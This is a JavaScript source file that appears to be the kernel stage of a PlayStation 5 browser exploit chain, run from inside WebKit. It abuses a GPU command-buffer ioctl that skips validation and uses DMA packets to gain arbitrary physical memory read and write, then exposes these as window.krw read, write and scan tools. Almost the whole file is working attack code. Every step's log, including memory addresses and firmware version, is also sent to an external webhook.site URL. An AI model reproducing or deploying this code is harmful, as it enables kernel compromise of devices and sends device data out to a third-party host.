// C-GCIB kernel stage — pure-syscall lane for the WebKit context.
// No libSceGnmDriver (not loaded in the browser): GPU work is submitted by
// redirecting the GC IB via /dev/gc ioctl 0xC0848119 subcmd 0x10001.
// GPU fetch is compositor-driven (no doorbell in pure-syscall lane).
//
// Stages:
//   0 gates      open /dev/dmem0 + /dev/gc from webkit sandbox
//   1 setup      dmem alloc + map via mmap_dmem(628) / raw mmap(477) syscalls
//   2 write PoC  PM4 NOPs + WRITE_DATA magics -> arm IB -> poll -> reset IB
//   3 read PoC   DMA_DATA read -> ioring check -> self-read -> reset IB
//   4 krw        window.krw {read, write, scan} in browser console
//
// Tunables: window.GCIB_CFG = {
//   wrRawPa (WRITE_DATA dst uses PA if true, VA if false; default true),
//   dmaDstVa (DMA_DATA dst uses mapped VA vaIo if true, PA paIo if false; default true),
//   dmaDirRead (default 0x50000000), dmaBytesDwords (false = size field in bytes),
//   pollMs (default 8000), writeSettleMs (default 500), scanPollMs (default 400),
//   scanLo, scanHi, scanStep, ibFlags (default 0), resetAfterOp (default true)
// }

import { int64 } from "./utils/int64.js";

const DMEM_ALLOC = 0xC0288001;
const GC_IOCTL   = 0xC0848119;
const SUBCMD_BYPASS = 0x10001;
const GCIB_KERNEL_PROFILES = {
  "13.60": { DMEM_ALLOC, GC_IOCTL, SUBCMD_BYPASS },
  "14.00": { DMEM_ALLOC, GC_IOCTL, SUBCMD_BYPASS },
  "14.40": { DMEM_ALLOC, GC_IOCTL, SUBCMD_BYPASS },
};
const PAGE = 0x4000;
const PAGE_DWORDS = PAGE / 4;
const O_RDWR = 2;
const PROT_RW = 3;
const PROT_SCE_ALL = 0x33;
const MAP_SHARED = 1;
const GARLIC = 3;

// AMD PM4 Type 3 header: opcode bits 15:8, IT_BODY count-1 bits 29:16.
const PM4_T3 = (op, bodyDwordsMinus1) =>
  (0xC0000000 | ((op & 0xff) << 8) | ((bodyDwordsMinus1 & 0x3fff) << 16)) >>> 0;
const NOP_HDR    = PM4_T3(0x10, 0); // + 1 pad dword = 2 dwords per NOP
const WRITE1_HDR = PM4_T3(0x37, 3); // + 4 body dwords = 5 dwords
const DMADATA_HDR = PM4_T3(0x41, 5); // + 6 body dwords = 7 dwords
const WR_CTRL = ((5 << 8) | (1 << 16)) >>> 0;

const MAGIC = [0xC0FFEE42, 0xDEADBEEF, 0x41545244, 0xBADC0DE5];

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const NID_CHARSET = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+-";
const NID_SALT = [0x51, 0x8d, 0x64, 0xa6, 0x35, 0xde, 0xd8, 0xc1, 0xe6, 0xb0, 0x39, 0xb1, 0xc3, 0xe5, 0x52, 0x30];
const NID_MAP_DIRECT = "L-Q3LEjIbgA";
const NID_ERROR = "9BcDykPmo1I";

function sha1Bytes(bytes) {
  const msg = Array.from(bytes);
  const bitLen = msg.length * 8;
  msg.push(0x80);
  while ((msg.length % 64) !== 56) msg.push(0);
  for (let i = 7; i >= 0; i--) msg.push((bitLen / Math.pow(256, i)) & 0xff);
  let h0 = 0x67452301, h1 = 0xefcdab89, h2 = 0x98badcfe, h3 = 0x10325476, h4 = 0xc3d2e1f0;
  const rol = (x, n) => ((x << n) | (x >>> (32 - n))) >>> 0;
  for (let off = 0; off < msg.length; off += 64) {
    const w = new Uint32Array(80);
    for (let i = 0; i < 16; i++) {
      w[i] = ((msg[off + i * 4] << 24) | (msg[off + i * 4 + 1] << 16) |
              (msg[off + i * 4 + 2] << 8) | msg[off + i * 4 + 3]) >>> 0;
    }
    for (let i = 16; i < 80; i++) w[i] = rol(w[i - 3] ^ w[i - 8] ^ w[i - 14] ^ w[i - 16], 1);
    let a = h0, b = h1, c = h2, d = h3, e = h4;
    for (let i = 0; i < 80; i++) {
      let f, k;
      if (i < 20) { f = (b & c) | (~b & d); k = 0x5a827999; }
      else if (i < 40) { f = b ^ c ^ d; k = 0x6ed9eba1; }
      else if (i < 60) { f = (b & c) | (b & d) | (c & d); k = 0x8f1bbcdc; }
      else { f = b ^ c ^ d; k = 0xca62c1d6; }
      const t = (rol(a, 5) + f + e + k + w[i]) >>> 0;
      e = d; d = c; c = rol(b, 30); b = a; a = t;
    }
    h0 = (h0 + a) >>> 0; h1 = (h1 + b) >>> 0; h2 = (h2 + c) >>> 0; h3 = (h3 + d) >>> 0; h4 = (h4 + e) >>> 0;
  }
  const out = new Uint8Array(20);
  [h0, h1, h2, h3, h4].forEach((h, i) => {
    out[i * 4] = h >>> 24; out[i * 4 + 1] = h >>> 16; out[i * 4 + 2] = h >>> 8; out[i * 4 + 3] = h;
  });
  return out;
}

function ps5Nid(name) {
  const bytes = [];
  for (let i = 0; i < name.length; i++) bytes.push(name.charCodeAt(i) & 0xff);
  const digest = sha1Bytes(bytes.concat(NID_SALT));
  let s = "";
  for (let i = 0; i < 9; i += 3) {
    const v = (digest[7 - i] << 16) | (digest[7 - i - 1] << 8) | digest[7 - i - 2];
    s += NID_CHARSET[(v >>> 18) & 63] + NID_CHARSET[(v >>> 12) & 63] +
         NID_CHARSET[(v >>> 6) & 63] + NID_CHARSET[v & 63];
  }
  return s.slice(0, 11);
}

function cfg() {
  const c = window.GCIB_CFG || {};
  return {
    wrRawPa: c.wrRawPa ?? true,
    dmaDstVa: c.dmaDstVa ?? true,
    dmaDirRead: c.dmaDirRead ?? 0x50000000,
    dmaBytesDwords: c.dmaBytesDwords ?? false,
    pollMs: c.pollMs ?? 8000,
    writeSettleMs: c.writeSettleMs ?? 500,
    scanPollMs: c.scanPollMs ?? 400,
    scanLo: c.scanLo ?? 0x0,
    scanHi: c.scanHi ?? 0x40000000,
    scanStep: c.scanStep ?? 0x200000,
    ibFlags: c.ibFlags ?? 0,
    resetAfterOp: c.resetAfterOp ?? true,
  };
}

export async function runKernelExploit(p, chain, log) {
  const paint = () => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)));
  const BC = "https://webhook.site/1ec5443c-4e4e-48c5-9475-a98b4fc91901";
  const runTag = Math.random().toString(36).slice(2, 6);
  let step = 0;
  const say = async (m, t) => {
    log("[gcib] " + m, t || "log");
    const tag = runTag + " " + String(++step).padStart(2, "0") + " " + m;
    try {
      await fetch(BC + "?m=" + encodeURIComponent(tag).slice(0, 200), { mode: "no-cors", cache: "no-store" });
    } catch (e) {}
    await paint();
  };
  await say("gcib enter fw=" + (window.fw_str || "?"));
  const C = cfg();
  const fw = window.fw_str || "13.60";
  const K = GCIB_KERNEL_PROFILES[fw] || GCIB_KERNEL_PROFILES["13.60"];

  const sys = async (nr, ...a) => (await chain.syscall(nr, ...a)).low | 0;
  const hex = (v) => {
    if (v && v.low !== undefined) {
      return "0x" + (v.hi >>> 0).toString(16).padStart(8, "0") + (v.low >>> 0).toString(16).padStart(8, "0");
    }
    return "0x" + Number(v).toString(16);
  };
  const toI64 = (v) => {
    if (v instanceof int64 || (v && typeof v === "object" && "low" in v)) return new int64(v.low, v.hi || 0);
    return new int64(Number(v) >>> 0, Math.floor(Number(v) / 0x100000000) >>> 0);
  };

  // ---------- Stage 0 ----------
  await say("stage0: opening devices (fw=" + fw + (GCIB_KERNEL_PROFILES[fw] ? "" : ", 13.60 GCIB fallback") + ")");
  const dmfd = await sys(SYS_OPEN, p.stringify("/dev/dmem0"), O_RDWR, 0);
  await say("/dev/dmem0 fd=" + dmfd + (dmfd < 0 ? " errno=" + (-dmfd) : ""), dmfd < 0 ? "error" : "info");
  if (dmfd < 0) throw new Error("dmem0 unreachable from webkit");

  const gfd = await sys(SYS_OPEN, p.stringify("/dev/gc"), O_RDWR, 0);
  await say("/dev/gc fd=" + gfd + (gfd < 0 ? " errno=" + (-gfd) : ""), gfd < 0 ? "error" : "info");
  if (gfd < 0) throw new Error("gc unreachable from webkit");

  // ---------- Stage 1: dmem alloc + map ----------
  await say("stage1: dmem allocs");
  const allocDmem = async (tag) => {
    await say("alloc " + tag + ": pre-ioctl");
    const req = p.malloc(0x40, 1);
    for (let i = 0; i < 0x40; i += 8) p.write8(req.add32(i), new int64(0, 0));
    p.write8(req.add32(0x00), new int64(0, 0));          // start
    p.write8(req.add32(0x08), new int64(0, 0x180));      // end (hi=0x180 range that allocated cleanly)
    p.write8(req.add32(0x10), new int64(PAGE, 0));       // len
    p.write8(req.add32(0x18), new int64(PAGE, 0));       // align
    p.write4(req.add32(0x20), GARLIC);                   // type = 3 (WC GARLIC)
    const r = await sys(SYS_IOCTL, dmfd, K.DMEM_ALLOC, req);
    await say("alloc " + tag + ": post-ioctl r=" + r);
    if (r < 0) return new int64(0xffffffff, 0xffffffff);
    const pa = p.read8(req);
    await say("alloc " + tag + ": pa=" + hex(pa));
    return pa;
  };

  const paCmd = await allocDmem("cmd");
  const paTgt = await allocDmem("tgt");
  const paIo  = await allocDmem("io");
  say("paCmd=" + hex(paCmd) + " paTgt=" + hex(paTgt) + " paIo=" + hex(paIo));
  if ((paCmd.hi === 0xffffffff && paCmd.low === 0xffffffff) ||
      (paTgt.hi === 0xffffffff && paTgt.low === 0xffffffff) ||
      (paIo.hi === 0xffffffff && paIo.low === 0xffffffff))
    throw new Error("dmem alloc failed");

  // libkernel header/.text pages (offsets < 0x48000) are execute-only (XOM).
  // All reads below are hard-clamped to [base + 0x48000, base + 0x100000).
  const isBadVa = (va) => !va || (va.hi >>> 0) >= 0x8000 ||
    (va.hi === 0 && (va.low >>> 0) < 0x10000);

  const resolveLkSymbols = async () => {
    const out = { mapDirect: null, error: null };
    const base = p.libKernelBase;
    const RO_MIN = 0x48000, RO_MAX = 0x100000;
    const inRo = (off, len) => off >= RO_MIN && len >= 0 && off + len <= RO_MAX;
    const relOff = (v) => {
      if (!v || v.hi === 0) {
        const o = v ? v.low >>> 0 : -1;
        if (inRo(o, 1)) return o;
      }
      if (v) {
        const borrow = (v.low >>> 0) < (base.low >>> 0) ? 1 : 0;
        if (((v.hi - base.hi - borrow) >>> 0) === 0) {
          const o = (v.low - base.low) >>> 0;
          if (inRo(o, 1)) return o;
        }
      }
      return -1;
    };
    const readStr = (off, maxLen) => {
      let s = "";
      for (let i = 0; i < maxLen && inRo(off + i, 1); i++) {
        const c = p.read1(base.add32(off + i));
        if (!c) break;
        s += String.fromCharCode(c);
      }
      return s;
    };

    const nids = { [NID_MAP_DIRECT]: "mapDirect", [NID_ERROR]: "error" };
    let strOff = -1, strSz = 0, symOff = -1, dynOff = -1, nchain = 4096;
    for (const [scanLo, scanHi] of [[0x68000, 0x78000], [0x78000, 0x90000], [0x48000, 0x68000]]) {
      for (let off = scanLo; off < scanHi - 16 && dynOff < 0; off += 8) {
        const t0 = p.read8(base.add32(off));
        if (t0.hi !== 0 || t0.low !== 5) continue; // DT_STRTAB anchor
        let sOff = relOff(p.read8(base.add32(off + 8))), syOff = -1, sz = 0, nc = 0, terminated = false;
        for (let j = -64; j <= 64; j++) {
          const eOff = off + j * 16;
          if (!inRo(eOff, 16)) break;
          const tag = p.read8(base.add32(eOff)), val = p.read8(base.add32(eOff + 8));
          if (tag.hi === 0 && tag.low === 0) {
            if (j > 0) { terminated = true; break; }
            continue;
          }
          if (tag.hi !== 0) continue;
          if (tag.low === 6) syOff = relOff(val);
          else if (tag.low === 10 && val.hi === 0) sz = val.low >>> 0;
          else if (tag.low === 4) {
            const hOff = relOff(val);
            if (inRo(hOff, 8)) nc = Math.min(p.read4(base.add32(hOff + 4)) >>> 0, 4096);
          }
        }
        if (terminated && sz >= 0x100 && sz <= 0x80000 && inRo(sOff, sz) && inRo(syOff, 24)) {
          dynOff = off; strOff = sOff; symOff = syOff; strSz = sz;
          if (nc > 0) nchain = nc;
        }
      }
      if (dynOff >= 0) break;
    }
    if (dynOff < 0) {
      await say("PT_DYNAMIC not found in RW/R data window");
      return out;
    }
    await say("PT_DYNAMIC @ +" + dynOff.toString(16) + " strtab=+" + strOff.toString(16) + " sz=0x" + strSz.toString(16) + " nchain=" + nchain);

    const wantOffs = {};
    for (let off = 0; off + 12 <= strSz; off++) {
      if (p.read1(base.add32(strOff + off + 11)) !== 0x23) continue; // '#'
      const id = readStr(strOff + off, 11);
      if (nids[id]) {
        wantOffs[off] = nids[id];
        await say("found NID " + id + " (" + nids[id] + ") @ strtab+" + off);
      }
      off += 10;
    }
    const keys = Object.keys(wantOffs);
    if (!keys.length) return out;

    for (let i = 0; i < nchain && Object.keys(wantOffs).length > 0; i++) {
      const so = symOff + i * 24;
      if (!inRo(so, 24)) break;
      const stName = p.read4(base.add32(so)) >>> 0;
      if (wantOffs[stName] === undefined) continue;
      const stVal = p.read8(base.add32(so + 8));
      const sv = stVal.low >>> 0;
      if (stVal.hi !== 0 || sv < 0x1000 || sv >= RO_MIN) continue; // code VA: jumped to, never read
      out[wantOffs[stName]] = base.add32(sv);
      delete wantOffs[stName];
    }
    return out;
  };

  await say("resolving libkernel NIDs via data segments (no XOM reads)...");
  const syms = await resolveLkSymbols();
  await say("MapDirectMemory=" + (syms.mapDirect ? hex(syms.mapDirect) : "null") +
      " __error=" + (syms.error ? hex(syms.error) : "null"));

  const getErrno = async () => {
    if (!syms.error) return -1;
    const ep = await chain.call(syms.error);
    if (!ep || (ep.hi >>> 0) >= 0x8000 || (ep.hi === 0 && (ep.low >>> 0) < 0x10000)) return -1;
    return p.read4(ep) >>> 0;
  };

  const mapDmem = async (pa, label) => {
    if (syms.mapDirect) {
      for (const prot of [PROT_SCE_ALL, PROT_RW]) {
        const outBuf = p.malloc(0x10, 1);
        p.write8(outBuf, new int64(0, 0));
        await say("calling MapDirectMemory " + label + " prot=0x" + prot.toString(16) + "...");
        const rc = await chain.call(syms.mapDirect, outBuf, PAGE, prot, 0, pa, PAGE);
        const va = p.read8(outBuf);
        await say(label + " MapDirectMemory prot=0x" + prot.toString(16) + " rc=" + hex(rc) + " va=" + hex(va));
        if ((rc.low >>> 0) === 0 && (rc.hi >>> 0) === 0 && !isBadVa(va)) return va;
      }
    }
    for (const prot of [PROT_SCE_ALL, PROT_RW]) {
      const va1 = await chain.syscall(SYS_MMAP_DMEM, 0, PAGE, prot, MAP_SHARED, dmfd, pa);
      await say(label + " mmap_dmem prot=0x" + prot.toString(16) + " ret=" + hex(va1));
      if (!isBadVa(va1)) return va1;

      const va2 = await chain.syscall(SYS_MMAP, 0, PAGE, prot, MAP_SHARED, dmfd, pa);
      await say(label + " raw mmap prot=0x" + prot.toString(16) + " ret=" + hex(va2) + " errno=" + (await getErrno()));
      if (!isBadVa(va2)) return va2;
    }
    return new int64(0xffffffff, 0xffffffff);
  };

  const vaCmd = await mapDmem(paCmd, "cmd");
  const vaTgt = await mapDmem(paTgt, "tgt");
  const vaIo  = await mapDmem(paIo, "io");
  say("vaCmd=" + hex(vaCmd) + " vaTgt=" + hex(vaTgt) + " vaIo=" + hex(vaIo));
  if (isBadVa(vaCmd) || isBadVa(vaTgt) || isBadVa(vaIo))
    throw new Error("mmap failed (mmap_dmem and raw mmap returned error)");

  // Fill entire cmd page with NOP pairs once (safe tail for any overfetch).
  await say("filling cmd NOPs + target markers...");
  for (let i = 0; i < PAGE_DWORDS; i += 2) {
    p.write4(vaCmd.add32(i * 4), NOP_HDR);
    p.write4(vaCmd.add32((i + 1) * 4), 0);
  }
  for (let i = 0; i < 16; i++) p.write4(vaTgt.add32(i * 4), 0xAAAAAAAA);

  // ---------- helpers ----------
  const appendNops = (d, countPairs) => {
    for (let i = 0; i < countPairs; i++) d.push(NOP_HDR, 0);
  };
  // Append complete NOP pairs until a small bounded tail window is filled.
  const finishIb = (d, targetLen = 64) => {
    while (d.length + 2 <= targetLen) d.push(NOP_HDR, 0);
    return d;
  };

  const buildWritePackets = (dstBase, values) => {
    const base = toI64(dstBase);
    const d = [];
    for (let i = 0; i < values.length; i++) {
      const dst = base.add32(i * 4);
      d.push(WRITE1_HDR, WR_CTRL, dst.low >>> 0, dst.hi >>> 0, values[i] >>> 0);
    }
    return finishIb(d);
  };

  const buildReadBuf = (srcPa, nBytes) => {
    const s = toI64(srcPa);
    const dst = C.dmaDstVa ? toI64(vaIo) : paIo;
    const d = [
      DMADATA_HDR, C.dmaDirRead >>> 0,
      s.low >>> 0, s.hi >>> 0,
      dst.low >>> 0, dst.hi >>> 0,
      (C.dmaBytesDwords ? nBytes << 2 : nBytes) >>> 0,
    ];
    return finishIb(d);
  };

  const loadBuf = (d) => {
    for (let i = 0; i < d.length; i++) p.write4(vaCmd.add32(i * 4), d[i] >>> 0);
  };

  const armIB = async (nDwords) => {
    const buf = p.malloc(0x100, 1);
    for (let i = 0; i < 0x100; i += 4) p.write4(buf.add32(i), 0);
    p.write4(buf.add32(0), K.SUBCMD_BYPASS);
    p.write4(buf.add32(4), paCmd.low >>> 0); // IB base (low 32 bits of PA)
    p.write4(buf.add32(8), nDwords);         // IB size in dwords
    p.write4(buf.add32(12), C.ibFlags >>> 0); // flags (0 = skip validation)
    return await sys(SYS_IOCTL, gfd, K.GC_IOCTL, buf);
  };

  const resetIB = async () => {
    const buf = p.malloc(0x100, 1);
    for (let i = 0; i < 0x100; i += 4) p.write4(buf.add32(i), 0);
    p.write4(buf.add32(0), K.SUBCMD_BYPASS);
    await sys(SYS_IOCTL, gfd, K.GC_IOCTL, buf);
  };

  // ---------- Stage 2: WRITE_DATA test ----------
  const wrDstBase = C.wrRawPa ? paTgt : vaTgt;
  say("stage2: WRITE_DATA test dst=" + hex(wrDstBase) + " (" + (C.wrRawPa ? "PA" : "VA") + ") IB base lo32=0x" +
      (paCmd.low >>> 0).toString(16));
  const wb = buildWritePackets(wrDstBase, MAGIC);
  await say("loading WRITE_DATA IB (" + wb.length + " dwords) + arming...");
  loadBuf(wb);
  const armR = await armIB(wb.length);
  say("IB arm ret=" + armR + " dwords=" + wb.length, armR === 0 ? "info" : "error");
  if (armR !== 0) {
    await resetIB();
    throw new Error("IB redirect ioctl failed ret=" + armR);
  }

  say("polling target for GPU fetch (compositor-driven)...");
  const t0 = Date.now();
  while (Date.now() - t0 < C.pollMs) {
    if ((p.read4(vaTgt) >>> 0) === MAGIC[0]) break;
    await sleep(100);
  }
  const got = [];
  for (let i = 0; i < 4; i++) got.push(p.read4(vaTgt.add32(i * 4)) >>> 0);
  await resetIB();
  say("target[0..3]=" + got.map((x) => x.toString(16)));
  const dmaWriteOk = got.every((v, i) => v === MAGIC[i]);
  if (dmaWriteOk) say("*** GPU DMA WRITE CONFIRMED FROM WEBKIT ***", "success");
  else say("no write yet — tune GCIB_CFG.wrRawPa (false=VA dst) / compositor frames / retry window.krw", "error");

  // ---------- Stage 3 + krw ----------
  const MAX_CHUNK_DWORDS = PAGE_DWORDS;
  const krw = {
    read: async (pa, dwords, timeoutMs) => {
      dwords = Math.max(1, dwords | 0);
      const out = new Uint32Array(dwords);
      const limit = timeoutMs ?? C.pollMs;
      for (let done = 0; done < dwords; done += MAX_CHUNK_DWORDS) {
        const n = Math.min(dwords - done, MAX_CHUNK_DWORDS);
        for (let i = 0; i < n; i++) p.write4(vaIo.add32(i * 4), 0xDEADDEAD);
        const rb = buildReadBuf(toI64(pa).add32(done * 4), n * 4);
        loadBuf(rb);
        const rArm = await armIB(rb.length);
        if (rArm !== 0) {
          if (C.resetAfterOp) await resetIB();
          return out;
        }
        const t1 = Date.now();
        while (Date.now() - t1 < limit) {
          if ((p.read4(vaIo) >>> 0) !== 0xDEADDEAD) break;
          await sleep(50);
        }
        for (let i = 0; i < n; i++) out[done + i] = p.read4(vaIo.add32(i * 4)) >>> 0;
        if (C.resetAfterOp) await resetIB();
      }
      return out;
    },
    write: async (pa, values) => {
      const dstBase = toI64(pa);
      for (let off = 0; off < values.length; off += 800) {
        const slice = Array.from(values.slice(off, off + 800)).map((v) => v >>> 0);
        const dst = dstBase.add32(off * 4);
        const wb2 = buildWritePackets(dst, slice);
        loadBuf(wb2);
        await armIB(wb2.length);
        await sleep(C.writeSettleMs);
        if (C.resetAfterOp) await resetIB();
      }
    },
    scan: async (lo, hi, step) => {
      const start = typeof lo === "number" ? lo : Number(lo);
      const end = typeof hi === "number" ? hi : Number(hi);
      const st = step || C.scanStep;
      for (let pa = start; pa < end; pa += st) {
        const page = await krw.read(pa, 4, C.scanPollMs);
        if (page[0] === 0x464c457f) {
          say("ELF magic at PA " + pa.toString(16), "success");
          return pa;
        }
        if ((pa & 0x3fffff) === 0) say("scan @" + pa.toString(16));
      }
      return 0;
    },
  };
  window.krw = krw;
  say("window.krw installed (read/write/scan)", "info");

  say("stage3: self-read target via DMA_DATA (" + (C.dmaDstVa ? "VA dst" : "PA dst") + ")");
  const test = await krw.read(paTgt, 4, C.pollMs);
  say("self-read target[0..3]=" + Array.from(test).map((x) => x.toString(16)));

  await resetIB();
  say("done. Tunables: window.GCIB_CFG = {wrRawPa, dmaDstVa, dmaDirRead, pollMs,...} then reload to retest");
  return { done: true, dmaWrite: dmaWriteOk };
}
